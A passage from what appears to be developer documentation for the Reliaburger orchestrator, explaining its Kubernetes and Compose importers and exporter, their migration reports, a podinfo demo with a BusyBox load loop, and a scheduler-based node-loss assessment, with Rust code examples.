- `readinessProbe` (`httpGet`, `tcpSocket` or `exec`) → `health`, with the liveness and startup probes folded in (below)
- `strategy.rollingUpdate.maxSurge` → `deploy.max_surge`
- `terminationGracePeriodSeconds` → `stop_grace`, and the container's `lifecycle.stopSignal` and exec `preStop` → `stop_signal` and `pre_stop` (chapter 18 tells that story; until 0.2.4 the grace became `deploy.drain_timeout`, which is the drain before the signal, not the wait after it)
- `nodeSelector` → `placement.required`
- `initContainers` → `init` (image, `command` plus `args`, and their own `env`)

DaemonSets become `replicas = "*"`. StatefulSets produce a warning because Reliaburger doesn't have ordered startup or stable network IDs. Jobs and CronJobs map directly. The whole mapping above runs through one shared `pod_spec_to_app` helper, whatever the workload kind — that wasn't always true, and the section below explains what it cost while it wasn't.

Three of those rows have a history: `command`, `namespace`, and env values used to be silently dropped. A Deployment running `python -m worker.main` would import as an app running the image's default entrypoint. No error, no warning — the config just did something different from the original. Silent data loss during migration is the worst kind, because you only discover it when the workload misbehaves in production.

`args` has a history of its own. For a long time the importer glued `command` and `args` into one vector, which was harmless while runc ignored the image's config anyway. Once runc started honouring `Entrypoint` and `Cmd` (Chapter 1), gluing became a bug: a manifest with only `args` would have replaced the image's entrypoint with its arguments. So they're separate fields now, on both sides (the exporter took longer to catch up than it should have; see the third pass below).

Ports are the other place where a quiet mapping would lie. A Kubernetes Service can listen on port 80 and forward to container port 9898, and it can expose several ports. A Reliaburger app has one port, and `frontend:9898` reaches it on the same number. The importer follows the Service's `targetPort` (resolving names like `http` against the container's ports) to pick the app's port, and then says what it couldn't keep: the Service port that clients used to dial, any further Service ports, container ports nothing routes to, and a Service that selects no workload. (A readiness probe that ran a command or opened a TCP socket was on that list until 0.4.0.)

Probes were the next place a quiet mapping would have lied, and 0.4.0 gave them somewhere to go (#634). Kubernetes has three probes; Reliaburger has one check that decides startup, readiness and restart (chapter 1, "Withdraw early, restart late"). So `import_probes` folds three into one. The readiness probe is the check, whatever its kind. A liveness probe that asks the same question (`same_handler` compares the `httpGet`, `tcpSocket`, `exec` and `grpc` fields, which `k8s-openapi` derives `PartialEq` for) becomes `restart_after = failureThreshold × periodSeconds`; one that asks a different question is dropped with a warning, because we restart on the one check. A manifest with *no* liveness probe gets `restart = false`. That one surprised us while writing it: Kubernetes never restarts a pod for failing readiness, so an import that left our default `restart_after` in place would have quietly added restarts the manifest never asked for. A `startupProbe` becomes `startup_timeout`. gRPC probes stay out, with a warning that names `grpc_health_probe`, which runs as an exec check. Each mapping has its own test, and every one ends with `config.validate()`: an import that writes TOML `relish apply` refuses is a bug, not a warning.

Env vars that use `valueFrom` (secret refs, configmap refs, field refs) still can't map automatically — there's no way to reach into another cluster's secret store. But now they land in the migration report as warnings naming each variable, instead of vanishing. The rule the importer follows: convert what you can, warn about what you can't, drop nothing silently.

Init containers broke that rule for longer than anyone noticed. The importer kept an init container's image and command and dropped its `env`, and the migration report said nothing, because `InitContainerSpec` had no field to hold it. An outside evaluation found it (#1498), on Online Boutique's `loadgenerator`, whose init container polls `$FRONTEND_ADDR`. There's a wrinkle: that variable is on the main container too, and since 0.2.1 an init inherits the app's environment, so this particular app happened to survive. An init variable the main container doesn't have didn't. The fix runs each init through the same `import_env` as the app, so it gets ConfigMap flattening and every warning for free, then prefixes the warnings with `initContainer NAME:`. It also leaves out a value the app already holds, since the init inherits it. The price of doing it properly was a new field in replicated state: `InitContainerSpec` has `#[serde(deny_unknown_fields)]`, so a 0.2.4 node can't decode an app that sets it, which moved the formats to 56/73 and a patch release onto the full gate. `relish export` learnt the other direction at the same time. It used to report init containers as not exported yet, and now writes them as ordinary init containers, with the app's image and env filled in, because Kubernetes passes neither on.

`envFrom` used to vanish without a word. Now a `configMapRef` to a ConfigMap in the same input and namespace is flattened into `env`, applying its `prefix`, with explicit `env` entries winning the way they do in Kubernetes. That's still reported: a later edit to the ConfigMap won't reach the app any more, and the operator should know the link is gone. A `secretRef`, or a ConfigMap that isn't in the input, gets a warning naming it.

Jobs had the same disease. A `completions: 50` Job imported as a single run, silently. `backoffLimit` and the pod's `activeDeadlineSeconds` now map onto `max_attempts` and `task_timeout_secs`, the run-policy fields 0.2.0 added (`backoffLimit` counts retries, so it's off by one from attempts, and anything above 9 is capped at Reliaburger's limit of 10, with a warning). A Job-wide `activeDeadlineSeconds` becomes the per-attempt timeout, with a warning, because the two don't mean the same thing. Everything else that changes how often a job runs (`completions`, `parallelism`, `completionMode`, a CronJob's `timeZone` and `startingDeadlineSeconds`) and everything a job's pod carries that a `[job.*]` can't (`workingDir`, the user, `nodeSelector`, tolerations, affinity, sidecars, volumes) gets a warning per field.

Every one of those fixes added a warning for one field, and that's how the problem kept coming back. The November 2026 audit (#2461) counted the fields still dropped without a word: a StatefulSet's `volumeClaimTemplates` and every container's `volumeMounts`, so the usual Postgres StatefulSet imported as an app with no volume and a report that never mentioned storage; `imagePullSecrets`; `hostNetwork`; `startupProbe`; the hardening half of `securityContext`; a `Recreate` strategy. For a plain Deployment the report could be empty, and `--strict`, the CI gate, passed. Thirty more `if` statements would have fixed that list and left the next one.

So the importer now checks itself. After it converts a resource it serialises the typed object back to JSON (`serde_json::to_value` works on any `Serialize` type, and the `k8s_openapi` types are all `Serialize`) and walks every field against a table of rules for that kind:

```rust
enum FieldUse {
    Read,
    Ignored,
    Dropped { when: Values, why: &'static str },
}

struct FieldRule {
    path: String,
    field_use: FieldUse,
}
```

`Read` means a conversion maps the field or already reports it in its own words. `Ignored` is for fields with nothing to lose: metadata, `status`, selectors, history limits. `Dropped` is reported, unless `when` says its value is the Kubernetes default, and `why` says what to do instead. A path such as `spec.template.spec.containers[*].volumeMounts[*].mountPath` uses `[*]` for any element, `[0]` for the first and `[+]` for the rest, which is how the first container (the app) and the others (sidecars) get different rules. The walk descends while some rule reaches deeper, applies the longest rule that matches, and reports anything no rule covers as `PATH = VALUE is not imported`. That last part is the point. The default is to warn, so a field Kubernetes adds next year shows up in the report instead of vanishing. `an_ordinary_deployment_imports_without_a_warning` keeps the other side honest: a Deployment as `kubectl get -o yaml` prints it, defaults and all, still imports with an empty report, so the walk doesn't bury the warnings that matter.

### The migration report

Every import produces a report on stderr: what was converted, what was approximated, and what was dropped.

```
Converted:
  + Deployment/web → [app.web]

Approximated (review recommended):
  ~ StatefulSet/redis — ordering guarantees and stable network IDs lost

Dropped (no Reliaburger equivalent):
  - MyCustomResource/foo — no Reliaburger equivalent
  - ServiceAccount/worker-sa — no Reliaburger equivalent
```

CRDs, ServiceAccounts, PodDisruptionBudgets, RBAC — these either have no equivalent or are handled automatically by Reliaburger (SPIFFE replaces ServiceAccounts, deploy config replaces PDBs). The report tells you exactly what to review.

### Skipping the TOML

Import-then-apply is two commands and a file you didn't want. So `relish apply` takes Kubernetes YAML directly, from a path or an `https://` URL:

```sh
relish apply -f https://reliaburger.com/demo/podinfo.yaml
```

How does it know? A top-level `apiVersion:` line isn't valid TOML, so a document with `apiVersion:` and `kind:` at the start of a line can only be Kubernetes. So is a document that opens with `{` and names `"apiVersion"` and `"kind"`: TOML can't start with a brace, and JSON is YAML, so the same importer reads it unchanged. That document goes through the importer in memory, its migration report still lands on stderr (applying mustn't hide what it approximated), and the resulting `Config` is validated and applied like any TOML file.

For a while only `apply` knew this. `lint`, `deploy`, `diff` and `compile` called `Config::from_file`, so `relish lint podinfo.yaml` failed on the first line of a file `relish apply` would have run. Now all four go through `manifest::load_file`, which reads the file and hands it to the same `manifest::parse` that `apply` uses. One parser means one definition of "a manifest", and `local_config_commands_accept_kubernetes_yaml` holds the four commands to it.

The download is where a convenience turns into an attack surface, so it's deliberately narrow: HTTPS only (redirects too, via reqwest's `https_only`), a 30-second timeout and a 1 MiB cap enforced while reading, not just from the `Content-Length` header a server can lie about. The CLI accepts the manifest positionally or with `-f`, and clap's `ArgGroup` makes exactly one of them required:

```rust
#[command(group(clap::ArgGroup::new("manifest").required(true)))]
Apply {
    #[arg(group = "manifest")]
    path: Option<String>,
    #[arg(short = 'f', long = "file", group = "manifest")]
    file: Option<String>,
    // ...
}
```

A group is clap's way of saying "these arguments are alternatives": `required(true)` demands one, and membership in the group makes any two of them a usage error. The compiler can't express "exactly one of two `Option`s is `Some`" in the type, so clap checks it at parse time and the handler can rely on it.

### A demo that has to keep working

A migration story needs a real application to migrate, not a toy we wrote to pass. We picked podinfo in its three-tier shape: a frontend that calls a backend through `--backend-url=http://backend:9898/echo` and caches in redis through `--cache-server=tcp://redis:6379`. It's a widely used Kubernetes demo, and it leans on everything this chapter and the first one promise: the podinfo image runs `./podinfo` as user `app` from `/home/app`, the official Redis image needs its entrypoint to run as root and drop privileges, and both talk to each other by short Kubernetes names.

`examples/kubernetes/podinfo.yaml` keeps as close to upstream as we could and lists every edit in its header: images pinned by digest (redis from the ECR mirror to dodge Docker Hub rate limits), no `webapp` namespace or service account, HTTP probes instead of `exec: podcli check http`, three frontend replicas, redis's config file turned into arguments, and an ingress on `podinfo.localhost`. The import report still lists what it can't keep, and that's the point.

One edit isn't a migration at all. An idle demo gives the tour's metrics nothing to count and its faults nothing to hurt, so the manifest adds a `loadgen` Deployment: BusyBox, pinned by digest, running a shell loop.

```yaml
command:
  - /bin/sh
  - -c
  - |
    while true; do
      wget -q -T 5 -O /dev/null http://frontend:9898/
      wget -q -T 5 -O /dev/null --post-data loadgen http://frontend:9898/api/echo
      wget -q -T 5 -O /dev/null --post-data "$(date)" http://frontend:9898/cache/loadgen
      wget -q -T 5 -O /dev/null http://frontend:9898/cache/loadgen
      sleep 0.5
    done
```

It calls the frontend by its short service name, the way any other client in the cluster would. The echo goes on to the backend and the two `/cache` calls go through to redis. Why four calls and not three? The first version had three, and the VIP hands connections to the three frontends in turn, so every home-page request landed on one replica and every cache read on another. The latency chart then showed one frontend that never touched redis, which is accurate and useless. Four calls per loop rotate each kind of request across all three. There's no `set -e`, so a failed request (and during a fault, plenty fail) just moves the loop on. `-T 5` caps each one, so a black-holed connection costs five seconds rather than forever. Why not a proper load tester? Because the job is "some traffic, always", not "measure throughput", and BusyBox is already the image our own tests pin.

Two tests hold it in place. A portable one imports the file and checks the four apps it should produce. A provisioned-Linux one starts a real Bun with runc, eBPF, the DNS responder and ingress, runs `relish apply -f` on the file, and then goes through the ingress by host name: the home page must answer, `POST /api/echo` must come back as the backend's list of responses, and a value written to `/cache/demo` must read back from redis, and so must whatever the load generator wrote to `/cache/loadgen`.

It paid for itself on its first run. Every image the node's Pickle cache served failed with `digest mismatch for layer sha256:8d0c5e505441...: expected sha256:8d0c5e505441..., got sha256:8d0c5e5054411ef2...`. The two digests were the same; one of them had been printed. The cluster image source passed the config blob's digest along with `to_string()`, and `Digest`'s `Display` impl abbreviates to twelve hex digits for humans. In Rust, `Display` is the trait behind `{}` and `to_string()`, and nothing stops a type from making it lossy. The fix was `as_str()`, and the pickle suite now re-hashes the config blob against the digest it returns. Unit tests of the pull path never noticed, because they went round the cluster source rather than through it.

It paid again on its first CI run, less politely. It passed in our VM and failed on GitHub's runner with `frontend never reached the backend by name`, followed by Bun's startup log and nothing else. Were the containers even running? The test couldn't say, so the first fix was to the test: a failure now prints the last answer it got through the ingress, every instance's state, each app's logs, every runtime command's stderr, `runc list`, the kernel, runc version and user-namespace sysctls, and the host's FORWARD chain.

The frontend answering while the backend stayed out of reach was already a hint. Container to container traffic leaves one veth and enters another, so the host *forwards* it, and GitHub's runner has Docker installed. Docker sets the iptables FORWARD policy to DROP (so does ufw). Setting `iptables -P FORWARD DROP` in the VM reproduced the failure, and this time the test explained itself: all five containers running, the frontend's log saying `dial tcp 127.128.202.174:6379: i/o timeout`. Name resolution worked. The packets died between two containers. We couldn't fix it in our own nftables table, because netfilter doesn't work that way: an accept in one table just hands the packet to the next table on the same hook, and a drop anywhere is final. So `setup_container_network` now makes sure iptables' own FORWARD chain accepts what our `veth-…` interfaces send, and replies or DNATed published-port traffic towards them, ahead of whatever policy the host has. Every Ubuntu box with Docker or ufw would have hit this on day one. Better it was a CI runner.

### Compose: the same report, a different walk

More home labs have a `compose.yaml` than a Helm chart, so the next way in was obvious (#2110). `relish import -f compose.yaml` writes TOML and the same converted, approximated and dropped report, and `looks_like_compose` picks the importer the way `relish apply` picks Kubernetes: a top-level `services:` line and no `apiVersion:`.

The Kubernetes importer taught us what goes wrong first. It read typed structs, and every field serde didn't map was a field the report never mentioned, until the walk over `serde_json::to_value` caught up with them. Compose has no `k8s-openapi`. There's a JSON Schema, but a typed model of it would have the same blind spot the first Kubernetes importer had. So the Compose importer never builds structs. It reads the file as a `yaml_serde::Value`, applies `<<: *anchor` merges with `Value::apply_merge`, and goes through each service's keys in one `match`:

```rust
match key {
    _ if key.starts_with("x-") => {}
    "image" => match scalar_string(value) {
        Some(image) => app.image = Some(image),
        None => self.drop_key(resource, key, "isn't a string"),
    },
    "entrypoint" => /* ... */,
    "command" => /* ... */,
    // ... one arm per key we map ...
    other => self.drop_key(resource, other, unsupported_reason(other, &service.key)),
}
```

The last arm is the whole design. A Rust `match` must cover every value, and for a `&str` that means a catch-all; here the catch-all reports instead of ignoring. A key nobody planned for, `cap_add` or something Compose adds next year, can only land in the report. The first arm is a *guard* (`_ if ...`): a pattern that matches anything, but only when the condition holds. Compose ignores `x-*` keys because they only hold YAML anchors, so we do too.

The test side leans on that. The issue asked for a test per unsupported key, and forty near-identical functions would bury the point, so a `macro_rules!` macro writes them, one line each:

```rust
unsupported_service_key! {
    cap_add_is_reported: "cap_add" => "    cap_add: [NET_ADMIN]\n",
    a_named_network_is_reported: "networks media" => "    networks: [media]\n",
    deploy_resources_are_reported: "deploy.resources" => "    deploy:\n      resources:\n        limits: {memory: 512M}\n",
    // ...
}
```

`macro_rules!` is Rust's pattern-matching macro: its rule `$($test:ident: $key:literal => $extra:literal,)*` matches each line as an identifier, a string, `=>` and another string, and the body inside `$( ... )*` is repeated once per match, at compile time, before type checking ever sees it. Each line becomes a `#[test]` with its own name, so a failure says which key went quiet. Six snapshot tests cover real files (a web app with Postgres and a migration, Docker's WordPress sample, a linuxserver.io media stack, every shape of health check, env files, the long forms), and one more feeds every fixture's TOML back through `Config::parse` and `validate()`: an importer whose output `relish apply` refuses hasn't imported anything.

#### `depends_on`, honestly

`depends_on` was the key we most wanted to map and mostly can't. Reliaburger has no start-up graph between apps. It starts them independently, routes to an app only once its health check passes, and restarts an instance that exits. Most Compose files use `depends_on` to paper over exactly the race those three things handle, but not all of them: an app that exits on its first failed connection and never retries will crash-loop until the database is up. That's a behaviour change, and the report says it in the app's own words: `web must retry until db answers`.

There is one ordering, though, and it matches one Compose idiom exactly. A job with `run_before = ["app.web"]` must succeed before web's new revision goes out, and Compose's `condition: service_completed_successfully` means "this one-shot must finish first". That's a migration in both worlds. So the importer looks at every `depends_on` before it converts anything, and a service that something waits for that way becomes a `[job.migrate]` with `run_before` naming everything that waits. We considered the other obvious trick, an init container that loops until the database's port answers, and left it out. It needs a shell and `nc` in some image, it guesses the port, and it writes behaviour the user never asked for. A dropped line with a reason is more honest than a wait loop that looks like a translation.

#### Two things we chose not to do

Interpolation. `${POSTGRES_PASSWORD}` and `${PUID:-1000}` are everywhere in real files, and Compose fills them in from the shell and a `.env` file at `docker compose up`. The importer could read `.env` too, but then the TOML would depend on whose machine ran the import, and a secret from the shell would end up in a file someone commits. So it leaves the text as written, turns `$$` into `$` (Compose's escape) and names every string that uses a variable.

Ports. A Compose service with no `ports` is still reachable on every port by its neighbours, because they share a bridge network. A Reliaburger app is reachable only on its `port`. The importer could guess 5432 for anything called `postgres`, but a guess that's right nine times in ten is the tenth user's mystery outage. It warns instead, and the TOML is one line short until someone adds it.

#### What a first-time user tripped on

We ran a realistic `compose.yaml` through it the way someone arriving from
Compose would, and the first thing we typed was `relish apply compose.yaml`.
It answered with a TOML parse error at `name: shop`, which tells a newcomer
nothing. `manifest::parse` now checks, only once the TOML has failed, whether
the text looks like Compose, and says to run `relish import` instead.
Checking after the failure rather than before means a valid TOML file can
never be mistaken for Compose.

`looks_like_compose` lives in the importer, which only exists when `relish`
is built with the `kubernetes` feature. So `is_compose` comes in two
versions, each behind a `#[cfg(...)]` attribute that the compiler resolves
before type checking: one calls the importer, the other returns `false`.
That's how Rust does what C does with `#ifdef`, except that both versions
must be complete functions with the same signature, and a build without the
feature doesn't compile the importer at all.

The migration job had a quieter problem. Its `depends_on db` line said
Reliaburger "restarts migrate if it exits", which is what happens to an app.
A `run_before` job gets one attempt unless it sets `max_attempts`, so the
line now says to set one. And a missing file said only `No such file or
directory`; it names the file now.


Health checks came in two halves. A `healthcheck` that runs `curl` or `wget` against a local URL became an HTTP probe from the node from the start: cheaper than a process, and the same answer. Everything else (`pg_isready`, `redis-cli ping`, the three most common) was dropped until exec probes landed in 0.4.0 (#634). Now it runs as an exec check, the same command in the same container: `CMD` as written, `CMD-SHELL` or a bare string through `/bin/sh -c`, as Docker does. Compose never restarts a container for failing its check, so the import sets `restart = false`. `start_period`, the time in which Compose doesn't count failures, used to become `initial_delay`; it's now `startup_timeout`, plus the `retries` intervals Compose allows after it, because a five-second `start_period` on its own would give an app five seconds before it's given up.
### Export: the reverse direction

`relish export` reads a TOML config and produces multi-document K8s YAML. Each app becomes a Deployment + Service (or DaemonSet). Ingress, HPA, ConfigMap, and Secret resources are added when the relevant config sections exist.

Features with no K8s equivalent show up in the export report: `auto_rollback`, Smoker fault rules, process workloads, build jobs, `run_before` dependency ordering. The report suggests K8s alternatives where they exist (Argo Workflows for dependency ordering, NetworkPolicy for firewall rules).

#### Two ways to not export something

Reporting the unsupported features felt like the job was done. It wasn't, because it answered the wrong question. The report listed what Kubernetes *can't* express — and said nothing about what this exporter simply hadn't got round to.

Ten field families fell into that gap. `namespace`, `command`, `memory`, `cpu`, `gpu`, `health`, `volumes`, `init`, `config_file`, `placement`. Every one has a perfectly ordinary Kubernetes equivalent. Every one was dropped in silence, so the YAML looked complete and described a materially different workload.

Two of those are worth sitting with:

**`namespace`.** Dropped, so every resource landed in `default`. Two teams' apps called `web` collapsed into one — the exact collision instance identity fixed *inside* Reliaburger (chapter 2), reintroduced on the way out. And because the Service lost its namespace too, it would have gone looking for pods in `default` and found nothing. A migration that silently merges tenants is not a migration.

**`memory`/`cpu`.** Dropped, so a 512Mi-limited app exported as an unlimited pod. Kubernetes' scheduler would then place a workload it believed was free. This one's translation is unusually clean, because `ResourceRange` already carries a request *and* a limit:

```rust
if let Some(memory) = &app.memory {
    requests.insert("memory".to_string(), quantity(memory.request.to_string()));
    limits.insert("memory".to_string(), quantity(memory.limit.to_string()));
}
```

Two fields on each side, same meaning. Most of this exporter is lossy; it's nice when something isn't.

The remaining five are still not translated, and that's a defensible place to stop — they're real work, not a docs fix. What isn't defensible is saying nothing, so they go in a `dropped` list that is deliberately *not* the `unsupported` list:

```
Unsupported (no K8s equivalent):
  - [app.web.firewall] — use NetworkPolicy manually

Not exported yet (a K8s equivalent exists):
  ! [app.web] health — has a K8s equivalent (livenessProbe/readinessProbe) but is not exported yet
```

The distinction matters to the person reading it. "Unsupported" tells them to stop looking; "not exported yet" tells them a solution exists and they'll have to write it by hand today. Filing the second under the first is a small lie that costs someone an afternoon.

There's a general principle in here that keeps recurring in this project: an incomplete tool that reports its gaps is trustworthy, and a tool that quietly does less than it claims isn't — regardless of which one has more features.

#### The second pass: the bugs the first pass planted

A later line-by-line audit of both converters found another crop, and they're instructive because most of them are *consistency* failures — one code path fixed, its sibling left behind.

The export side first. The M28 pass added the namespace to every resource's metadata... except the Ingress, the one resource that referenced another by name. A namespaced app's Ingress landed in `default` and pointed at a Service that wasn't there. The job exporter kept only image and command, so a migration job's database credentials and memory limit vanished — the same env/resources mapping the app exporter had, sitting thirty lines up, unused. And the namespace exporter accepted a `NamespaceSpec` full of quota fields, ignored the argument entirely (`_ns`, the underscore quietly telling you it was never read), and emitted a bare Namespace while the module doc promised a ResourceQuota.

Two smaller export bugs had sharper teeth. A DaemonSet app with `[autoscale]` produced an HPA whose `scaleTargetRef` said `kind: Deployment` — pointing at a resource that doesn't exist, because the HPA block sat outside the branch that knew which kind it had emitted. And the autoscale target parser accepted only `"70%"`, while config validation also accepts the fraction form `"0.7"` — which exported as `type: Utilization` with no `averageUtilization`, a manifest the API server rejects. Both are now report entries instead of broken YAML: a DaemonSet can't be scaled (no scale subresource), so the honest output is no HPA and a sentence saying why.

The import side had the best bug of the batch. Kubernetes denominates CPU in *cores*: `cpu: "1"` means one core. Reliaburger denominates in millicores, and its own `ResourceRange` parser read a bare integer as exactly that. (It doesn't any more: app TOML now reads a bare CPU number as cores too, for the same reason. See Chapter 1.) Feed the K8s string to the Reliaburger parser — which is what the importer did — and `cpu: "1"` imports as one *millicore*. A thousand-fold under-read, and nothing said so, because the parse error path was `.ok()` and the values that did parse were silently wrong. The importer now has real K8s quantity parsers (cores to millicores, the full suffix zoo for memory), reads `requests` as well as `limits` (a requests-only Deployment — the common case — used to import with no resources at all), and warns on anything unparseable.

The rest of the import crop was the same shape as the export's: DaemonSets and StatefulSets kept only four fields while Deployments kept fourteen, fixed by extracting the shared `pod_spec_to_app` helper rather than copying the logic twice more. The HPA lookup keyed on the HPA's *own* name, so the conventional `api-hpa` → `api` pairing never matched and autoscaling silently disappeared — the comment above the lookup said "correlate by scaleTargetRef name", which is what it should have done and now does. And an Ingress or HPA that correlated with nothing just vanished, while ConfigMaps and Secrets got report entries — the sweep now covers all four.

Can you see the pattern? Almost none of these were hard to fix. They existed because the correct code was written once, for the most common kind, and the other kinds were stubbed "for now". If you take one habit from this section: when you fix a mapping for Deployments, grep for the sibling that handles DaemonSets before you close the ticket.

#### The third pass: a gate that didn't close

The 0.2.2 audit found that lesson unlearned in one more place. The importer split `command` and `args` properly, but the exporter still set only `command`, so importing then exporting `examples/kubernetes/podinfo.yaml` lost Redis's `--maxmemory 64mb --save "" --appendonly no`. The working directory and `runAsUser`/`runAsGroup` went the same way. All four now reach the container, and a test in `tests/suite/relish_cli.rs` runs the real binary over the podinfo file, there and back, and compares Redis's arguments.

Encrypted env values were the nastier case. They export as the placeholder `ENCRYPTED_VALUE`, which is right: the ciphertext is useless outside the cluster that holds the key. But nothing in the report said so, and the pod would start with `ENCRYPTED_VALUE` as its database password. Each one is now listed under "Not exported yet" as needing a Kubernetes Secret. A job's `max_attempts` and `task_timeout_secs` export too, as `backoffLimit` and the pod's `activeDeadlineSeconds`, the mirror image of the import mapping.

And `--strict`, sold as the CI gate for migrations, checked only the warnings. A manifest of nothing but a NetworkPolicy and a PersistentVolumeClaim, both dropped whole, passed it. It now fails on any warning *or* any dropped resource, and the error counts both.

Fixing all that turned up one more hole, in the job exporter. Jobs had grown `[firewall]`, `[egress]` and `overlap` since the exporter was written, and it ignored all three without a word. The app exporter already reported its firewall and egress as needing a NetworkPolicy, so the job exporter now says the same, and `replay_unknown` (Kubernetes has no switch for replaying a run whose node vanished) joins `pids` in the unsupported list. `overlap` is different: it has a home. A CronJob's `concurrencyPolicy` says whether a new run may start while the last one is still going, which is exactly what `overlap` means:

```rust
fn concurrency_policy(overlap: Option<OverlapPolicy>) -> &'static str {
    match overlap.unwrap_or_default() {
        OverlapPolicy::Allow => "Allow",
        OverlapPolicy::Forbid => "Forbid",
    }
}
```

The return type `&'static str` is a borrowed string slice that lives for the whole program, which is what a string literal is: it's baked into the binary, so there's nothing to allocate or free.

`unwrap_or_default()` on an `Option<T>` returns the value if there is one and `T::default()` if not. Here `OverlapPolicy` derives `Default` with `#[default]` on `Forbid`, so a job that never mentions `overlap` exports as `Forbid`. That's the whole point of writing it out: Kubernetes' default is `Allow`, so leaving the field unset would have quietly let a nightly backup start on top of the previous night's slow one. A translation that copies only the fields the user typed misses that the two systems disagree about defaults.

The other half was making `--strict` symmetrical. `relish export --strict` now exits 1 when the report has anything unsupported or not exported yet, so a CI job can check that a config still exports whole, the same way it checks an import.

## What if a node dies?

Three replicas of `web`, all healthy, all green. Is it safe? You can't tell from the count. If the scheduler put all three on one node (it was the only one with room that afternoon), one power cut takes the app down. If they're spread out but the two survivors are full, the app keeps serving on two and never gets its third back. A replica count looks like a promise and isn't one. [#631](https://github.com/reliaburger/reliaburger/issues/631) asked us to say what the cluster really promises, and 0.4.2, the release about nodes dying, was the place for it.

The tempting design is a second, simpler model: count the nodes, add up the free CPU, divide. We didn't build that, because it would disagree with the scheduler about exactly the cases that matter: a `required` label only one node has, a namespace quota, a volume app that waits for its node rather than moving, a node with room for half the request. Two models of placement drift apart, and the operator finds out which one was right on the night a node dies. So the assessment asks the scheduler. For each node an app runs on, the leader takes its cache, removes the node, and runs `plan_pass`, the same pure function the real placement pass is, then reads off what it did to the app.

```rust
fn plan_without(view: &ClusterView<'_>, lost: &BTreeSet<NodeId>) -> PassPlan {
    let mut cache = view.cache.clone();
    for node in lost {
        cache.remove_node(node);
    }
    // ... the same for gossip's alive, suspect, unheard and lapsed sets ...
    let mut quotas = crate::meat::quota::ledger_from_namespaces(&view.desired.namespaces);
    plan_pass(&mut cache, view.desired, &members, &mut quotas, view.dns_required)
}
```

`plan_pass` takes `&mut ClusterStateCache`: it reserves room as it places, so the next app in the pass sees what the last one took. That's why each imagined loss clones the cache first. The borrow checker wouldn't let two imagined losses share one `&mut` anyway, and it shouldn't: a reservation made while imagining node-1's death has no business in the world where node-2 died. The council's `DesiredState` goes in as a shared `&` reference, so the compiler guarantees the assessment can't change it. "Asking moves nothing" is one of #631's acceptance criteria, and here the type signature is most of the proof (the test `asking_for_an_assessment_moves_nothing` is the rest).

Apps share nodes, so one pass per node serves every app on it. The passes are kept in a `BTreeMap<BTreeSet<NodeId>, PassPlan>`, keyed by the set of lost nodes:

```rust
fn plan(&mut self, lost: &BTreeSet<NodeId>) -> &PassPlan {
    let view = self.view;
    self.plans
        .entry(lost.clone())
        .or_insert_with(|| plan_without(view, lost))
}
```

`entry` looks the key up once and returns a handle to the slot; `or_insert_with` runs the closure only if the slot is empty, and returns a reference to what's there either way. A `BTreeSet` can be a map key because it implements `Ord` (sets compare element by element), and a `BTreeMap` needs nothing else from its keys; a `HashMap` would need `Hash`, which `BTreeSet` has too, but the ordered map keeps the output in a stable order for free. The `let view = self.view;` line looks pointless and isn't. `self.view` is a shared reference, and copying it into a local before `self.plans.entry(...)` borrows `self` mutably lets the closure use `view` without touching `self`. Inside the closure, `self.view` would be a second borrow of `self` while the first, mutable one is alive, and the compiler refuses it. The caller has the same problem the other way round: it reads `passes.view.desired` into a local *before* calling `passes.plan(&lost)`, because the `&PassPlan` that comes back keeps `passes` mutably borrowed for as long as it's used.

What comes back is four answers, kept apart because they fail apart:

- **Serving.** Does the app have replicas on nodes that are left? This counts placements, not health: the other `wtf` checks report replicas that are placed and failing.
- **Replacement.** Did the pass place a replacement for everything that ran there? If not, why: the scheduler's own reason (no room, no node with the labels), the quota, a move in flight holding the replica, or the volume rule.
- **Data.** Was a managed volume only on that node? Then the replica waits for it, as it does today (#423), unless the app has a standby copy (Chapter 21). Then the assessment asks the leader's own failover rules whether the standby would take over, and says either that it comes back there after at least about two minutes and a start, losing up to its `max_loss`, or every reason it doesn't (#3305).
- **The council.** Does a majority of voters still answer? Without one, nothing can be rescheduled at all, whatever room the survivors have, so the replacement answer becomes `NoQuorum`. It's worse than that, too. Each node may route to other nodes' replicas only for a minute after the leader last answered it (Onion's view lease, Chapter 3), so with no leader the survivors keep serving only through their own nodes. The sentence says so.

Each answer is an enum with `#[serde(tag = "kind")]`, so the JSON reads `{"kind": "short", "missing": 1, "reason": "..."}`, and `LossOutcome::describe` turns the four into the one sentence `relish inspect` and `relish wtf` both print: `if large dies: it keeps serving on 1 replica, but no node can take 1 replacement: no node has room`. One function writes it, so the two commands can't word it differently.

A team can say what it expects with one line under `[placement]`: `survive_node_loss = true`, or `spread_across = "zone"` for losing every node with one value of a label. `wtf` checks the goal and warns when it doesn't hold. We were careful about two things. A node without the label is "unknown", never a zone of its own: inventing diversity is exactly the false comfort #631 is about. And declaring a goal restarts nothing. A node redeploys when its share of the spec changes, and `[placement]` is part of the spec, so `AppSpec::clear_resilience_goals` takes the goals out of both the node's share and the rollout's fingerprint, the same way `owner` and `provenance` are left out.

The scheduler doesn't place by the goals. That was a deliberate no. A goal that steered placement would be a second set of hard constraints beside `required`, with its own failure modes (what does the scheduler do when it can't meet one?), and #631 asks for an assessment. If the assessment says your zone goal fails, `required` and `preferred` labels are how you fix it, and you can see the fix work.

The leader answers from its scheduling loop, as proposal forecasts do (#1682): `GET /v1/resilience` sends a request down the loop's channel, and the loop *moves* its freshly built cache and its desired state into `tokio::task::spawn_blocking`, because a pass per node is CPU work that has no business on a runtime worker. Moving rather than cloning works because the loop is done with both for this tick: it answers and goes round again, and the compiler checks that no later line in the tick touches them. The review of the first version found the hole in it: every question started its own run, and nothing stopped a run whose asker had timed out, so an agent polling `relish wtf` every few seconds could stack them up. Now there's one run at a time. `InFlight` holds the waiters' `oneshot` senders behind a `tokio::sync::Mutex`; a question that arrives during a run joins the list and gets the same answer; and before each app the run asks whether every sender `is_closed()`, which a `oneshot` reports once its receiver has been dropped, and stops if nobody is listening. A guard whose `Drop` empties the list ends the run even if the assessment panics, so one bad run can't leave every later question waiting.

If any member is suspect, dead, or hasn't sent a fresh report, the whole answer is unknown and names it. You can't say what losing one node does while you're unsure about another: every app's replacements depend on what that member can take.

